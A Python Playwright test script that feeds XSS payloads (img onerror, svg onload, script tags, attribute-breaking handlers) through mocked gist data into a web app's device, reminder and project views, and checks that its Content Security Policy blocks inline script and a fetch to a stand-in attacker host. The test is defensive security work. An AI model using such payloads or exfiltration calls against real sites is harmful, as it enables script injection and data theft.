"""web/ in a real Chrome with a hostile shared memory: device names, ids, reminders, to-dos, projects and
messages that try to run script. Prints one JSON line. The microphone is Chrome's fake device."""
import datetime
import functools
import http.server
import json
import shutil
import socketserver
import sys
import threading
import time
from pathlib import Path

from playwright.sync_api import sync_playwright

ROOT = str(Path(sys.argv[1] if len(sys.argv) > 1 else Path(__file__).resolve().parents[1] / "web"))
REACTOR = Path(__file__).resolve().parents[1] / "dashboard/static/reactor.js"


class Quiet(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        if self.path.split("?")[0] == "/reactor.js" and not (Path(ROOT) / "reactor.js").exists():
            body = REACTOR.read_bytes()
            self.send_response(200)
            self.send_header("Content-Type", "text/javascript")
            self.end_headers()
            self.wfile.write(body)
            return
        super().do_GET()


class Server(socketserver.ThreadingMixIn, socketserver.TCPServer):
    daemon_threads = True


srv = Server(("127.0.0.1", 0), functools.partial(Quiet, directory=ROOT))
threading.Thread(target=srv.serve_forever, daemon=True).start()
BASE = f"http://127.0.0.1:{srv.server_address[1]}/"

HIT = "window.__hit=(window.__hit||0)+1"
EVIL = [f'"><img src=x onerror="{HIT}">', f'" onmouseover="{HIT}" autofocus onfocus="{HIT}" x="',
        f"'><svg onload='{HIT}'>", f"<script>{HIT}</script>"]
now = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
later = (datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(hours=3)).strftime("%Y-%m-%dT%H:%M:%SZ")
files = {"memory.json": json.dumps({"notes": {**{f"yapılacak: {e}": {"value": e, "updated": now} for e in EVIL},
                                               **{f"konum: {e}": {"value": f"1,2|{e}", "updated": now} for e in EVIL}}}),
         "recent.json": json.dumps([{"ts": now, "device": e, "role": "user", "text": e} for e in EVIL]),
         "reminders.json": json.dumps([{"id": f"r{i}", "due": later, "text": e, "from": e, "ts": now} for i, e in enumerate(EVIL)])}
for i, e in enumerate(EVIL):
    files[f"device-ev{i}.json"] = json.dumps({"id": f"ev{i}{e}", "name": e, "kind": ("phone", "pc", "tv", "tablet")[i], "seen": now,
                                              "battery": e, "disk": 95, "active": False, "ip": e})
    files[f"projects-ev{i}.json"] = json.dumps({"computer": e, "projects": [{"id": 1, "title": e, "status": e, "note": e}]})

out = {"hits": {}, "blocked": [], "errors": []}
with sync_playwright() as p:
    b = p.chromium.launch(executable_path=shutil.which("google-chrome") or shutil.which("chromium"),
                          args=["--no-sandbox", "--use-fake-device-for-media-stream", "--use-fake-ui-for-media-stream"])
    for kind in ("phone", "tablet", "tv", "projector", "watch"):
        ctx = b.new_context(viewport={"width": 412 if kind in ("phone", "watch") else 1280, "height": 800},
                            permissions=["microphone", "camera"], service_workers="block")

        def answer(route):
            r = route.request
            if r.url.startswith(BASE):
                return route.continue_()
            cors = {"Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "*", "Access-Control-Allow-Methods": "*",
                    "Access-Control-Expose-Headers": "ETag", "ETag": '"1"'}
            body = "{}"
            if "api.github.com/gists/" in r.url and r.method == "GET":
                body = json.dumps({"files": {k: {"content": v} for k, v in files.items()}})
            return route.fulfill(status=200, headers=cors, body=body)
        ctx.route("**/*", answer)
        page = ctx.new_page()
        page.on("console", lambda m: out["blocked"].append(m.text[:300]) if "Content Security Policy" in m.text else None)
        page.on("pageerror", lambda e: out["errors"].append(str(e)[:200]))
        page.add_init_script("localStorage.setItem('friday_web', JSON.stringify({id:'me1', key:'k', tok:'ghp_t', gist:'g', "
                             f"kind:'{kind}', devName:'Test', city:'Ankara'}}))")
        page.goto(BASE + "index.html")
        page.wait_for_timeout(2500)
        for button in ("b-menu", "b-chat", "t-agenda", "t-pc"):
            page.evaluate("id => { const b = document.getElementById(id); if (b) b.click(); }", button)
            page.wait_for_timeout(350)
        page.evaluate("document.querySelectorAll('[onmouseover],[data-remove-dev],.dev,.row2').forEach(e => e.dispatchEvent(new Event('mouseover')))")
        out["hits"][kind] = page.evaluate("window.__hit || 0")
        out.setdefault("seen", {})[kind] = page.evaluate("(document.getElementById('devs') || {}).textContent.includes('onerror')")
        out.setdefault("handlers", {})[kind] = page.evaluate("document.querySelectorAll('body [onerror],body [onmouseover],body [onload],body [onfocus]').length")
        if kind == "phone":
            out["worklet"] = page.evaluate("""async () => { const s = await navigator.mediaDevices.getUserMedia({audio:true});
              const c = new AudioContext(); await c.audioWorklet.addModule('mic-worklet.js'); const n = new AudioWorkletNode(c, 'jp');
              const got = new Promise(r => { n.port.onmessage = e => r(e.data.length); setTimeout(() => r(0), 4000); });
              c.createMediaStreamSource(s).connect(n); await c.resume(); return await got; }""") if (Path(ROOT) / "mic-worklet.js").exists() else 0
            out["camera"] = page.evaluate("navigator.mediaDevices.getUserMedia({video:true}).then(s => s.getVideoTracks().length)")
            before = len(out["blocked"])
            out["inline_blocked"] = page.evaluate(f"""() => {{ const s = document.createElement('script'); s.textContent = "window.__inl=1";
              document.body.appendChild(s); const d = document.createElement('div'); d.innerHTML = '<img src=x onerror="window.__inl=1">';
              document.body.appendChild(d); return new Promise(r => setTimeout(() => r(!window.__inl), 600)); }}""")
            out["steal_blocked"] = page.evaluate("fetch('https://evil.example/?k=1').then(() => false, () => true)")
            page.wait_for_timeout(200)
            del out["blocked"][before:]
            for name, js in (("map", "https://www.google.com/maps?output=embed"), ("youtube", "https://www.youtube.com/embed/x")):
                page.evaluate("u => { const f = document.createElement('iframe'); f.src = u; document.body.appendChild(f); }", js)
                page.wait_for_timeout(300)
        ctx.close()
    b.close()
print("RESULT " + json.dumps(out, ensure_ascii=False))
